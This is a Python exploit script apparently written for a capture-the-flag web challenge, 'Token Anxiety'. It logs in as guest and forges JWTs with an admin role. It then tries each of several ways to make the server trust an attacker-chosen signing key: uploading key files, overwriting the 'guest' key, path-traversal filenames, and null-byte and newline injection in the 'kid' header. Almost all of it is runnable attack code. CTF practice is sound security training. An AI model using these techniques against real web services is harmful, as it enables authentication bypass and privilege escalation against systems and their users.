#!/usr/bin/env python3
"""
Token Anxiety - Focused Exploit
Key insight from recon:
  - JWT header has kid:"guest"
  - Upload returns filename as-is
  - kid="key.txt" → "unknown key id" (server looks up kid by name)
  - Need to find how kid maps to uploaded file

Theories:
  A) kid = filename without extension → upload "pwned", use kid="pwned"
  B) kid = filename with extension   → upload "pwned.txt", kid="pwned.txt"  (tried, failed)
  C) Overwrite existing kid "guest"  → upload file named "guest" with known content
  D) Path traversal in filename      → upload "../keys/admin" to create new kid
  E) kid = full path /uploads/key.txt (or similar)
"""
import requests, json, base64, hmac, hashlib

BASE = "http://token-anxiety.ctf.fr13nds.team"
KNOWN_KEY = "pwned"

def b64e(data):
    if isinstance(data, str): data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def b64d(s):
    return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))

def make_jwt(header, payload, secret=b''):
    h = b64e(json.dumps(header, separators=(',',':')))
    p = b64e(json.dumps(payload, separators=(',',':')))
    sig = hmac.new(
        secret if isinstance(secret, bytes) else secret.encode(),
        f"{h}.{p}".encode(), hashlib.sha256
    ).digest()
    return f"{h}.{p}.{b64e(sig)}"

def try_flag(token, label):
    r = requests.get(f"{BASE}/flag", headers={"Authorization": f"Bearer {token}"})
    marker = r.status_code == 200 or 'flag' in r.text.lower() or 'aitu' in r.text.lower()
    tag = "  [!!!] HIT" if marker else "      "
    print(f"{tag} [{label}] {r.status_code} → {r.text[:150]}")
    if marker:
        print(f"\n*** FLAG: {r.text} ***\n")
    return marker

# Login
s = requests.Session()
r = s.post(f"{BASE}/login", json={"username":"guest","password":"guest"})
token_raw = r.json()["token"]
orig_header = json.loads(b64d(token_raw.split('.')[0]))
orig_payload = json.loads(b64d(token_raw.split('.')[1]))
admin_payload = {**orig_payload, "role": "admin", "sub": "admin"}
print(f"Original header:  {orig_header}")
print(f"Original payload: {orig_payload}\n")

# ── Theory A: kid = filename without extension ─────────────────
print("="*55)
print("[A] Upload 'pwned' (no ext), use kid='pwned'")
print("="*55)
r = s.post(f"{BASE}/upload",
    files={"file": ("pwned", KNOWN_KEY.encode(), "application/octet-stream")})
print(f"  Upload 'pwned': {r.status_code} → {r.text}")
t = make_jwt({**orig_header, "kid": "pwned"}, admin_payload, KNOWN_KEY)
try_flag(t, "kid=pwned no-ext")

# ── Theory B-variant: kid = path /uploads/<name> ───────────────
print("\n" + "="*55)
print("[B] Try kid with full path prefixes")
print("="*55)
# First upload a known file
r = s.post(f"{BASE}/upload",
    files={"file": ("secret.txt", KNOWN_KEY.encode(), "text/plain")})
print(f"  Upload 'secret.txt': {r.status_code} → {r.text}")

for prefix in ["/uploads/", "uploads/", "/tmp/", "/app/uploads/",
               "/static/uploads/", "/var/www/uploads/", "/files/"]:
    for name in ["secret.txt", "secret", "key.txt", "key"]:
        kid = prefix + name
        t = make_jwt({**orig_header, "kid": kid}, admin_payload, KNOWN_KEY)
        r = requests.get(f"{BASE}/flag", headers={"Authorization": f"Bearer {t}"})
        if r.status_code != 401 or 'flag' in r.text.lower():
            print(f"  [!] kid={kid}: {r.status_code} → {r.text[:150]}")
        else:
            # Only print non-"unknown key id" errors to reduce noise
            if "unknown key id" not in r.text:
                print(f"  kid={kid}: {r.status_code} → {r.text[:80]}")

# ── Theory C: Overwrite kid "guest" by uploading file named "guest" ──
print("\n" + "="*55)
print("[C] Upload file named 'guest' to overwrite existing key")
print("="*55)
r = s.post(f"{BASE}/upload",
    files={"file": ("guest", KNOWN_KEY.encode(), "application/octet-stream")})
print(f"  Upload 'guest': {r.status_code} → {r.text}")
# Now try signing with known content as the "guest" key
t = make_jwt({**orig_header, "kid": "guest"}, admin_payload, KNOWN_KEY)
try_flag(t, "overwrite kid=guest")

# Also try with the original key format (guest.txt)
r = s.post(f"{BASE}/upload",
    files={"file": ("guest.txt", KNOWN_KEY.encode(), "text/plain")})
print(f"  Upload 'guest.txt': {r.status_code} → {r.text}")
t = make_jwt({**orig_header, "kid": "guest"}, admin_payload, KNOWN_KEY)
try_flag(t, "overwrite kid=guest via guest.txt")

# ── Theory D: Path traversal in filename ──────────────────────────
print("\n" + "="*55)
print("[D] Path traversal in upload filename")
print("="*55)
traversal_names = [
    ("../keys/admin",   "admin"),
    ("../keys/newkey",  "newkey"),
    ("../../keys/admin","admin"),
    ("../admin",        "admin"),
    ("../newkey",       "newkey"),
    ("%2e%2e%2fkeys%2fadmin", "admin"),
    ("....//keys//admin", "admin"),
]
for fname, kid_val in traversal_names:
    r = s.post(f"{BASE}/upload",
        files={"file": (fname, KNOWN_KEY.encode(), "text/plain")})
    reported = r.text[:100] if r.status_code == 200 else f"FAIL {r.status_code}"
    print(f"  Upload '{fname}': {reported}")
    if r.status_code == 200:
        t = make_jwt({**orig_header, "kid": kid_val}, admin_payload, KNOWN_KEY)
        try_flag(t, f"kid={kid_val} via traversal")

# ── Theory E: kid is set from upload filename directly ────────────
print("\n" + "="*55)
print("[E] Upload custom filenames, use exact filename as kid")
print("="*55)
for name in ["admin", "root", "staff", "superuser", "administrator"]:
    r = s.post(f"{BASE}/upload",
        files={"file": (name, KNOWN_KEY.encode(), "application/octet-stream")})
    if r.status_code == 200:
        resp = r.json()
        reported_name = resp.get("filename", name)
        print(f"  Upload '{name}' → filename='{reported_name}'")
        for kid_try in [name, reported_name, f"/uploads/{reported_name}"]:
            t = make_jwt({**orig_header, "kid": kid_try}, admin_payload, KNOWN_KEY)
            try_flag(t, f"kid={kid_try}")

# ── Theory F: kid injection via null byte / special chars ─────────
print("\n" + "="*55)
print("[F] kid special chars / null byte")
print("="*55)
for kid_val in [
    "guest\x00.txt",        # null byte truncation
    "guest/../admin",       # path traversal in kid itself
    "guest\nguest",         # newline
    "../uploads/pwned",
    "uploads/pwned",
]:
    t = make_jwt({**orig_header, "kid": kid_val}, admin_payload, KNOWN_KEY)
    r = requests.get(f"{BASE}/flag", headers={"Authorization": f"Bearer {t}"})
    if "unknown key id" not in r.text or r.status_code == 200:
        print(f"  kid={repr(kid_val)}: {r.status_code} → {r.text[:150]}")
    else:
        print(f"  kid={repr(kid_val)}: unknown key id (expected)")

# ── Final: dump what /upload returns for various inputs ───────────
print("\n" + "="*55)
print("[INFO] Upload response details")
print("="*55)
for name, content in [
    ("test123.txt", b"test123"),
    ("test123",     b"test123"),
]:
    r = s.post(f"{BASE}/upload", files={"file": (name, content, "text/plain")})
    print(f"  POST /upload name='{name}': {r.status_code} → {r.text}")

print("\n[Done]")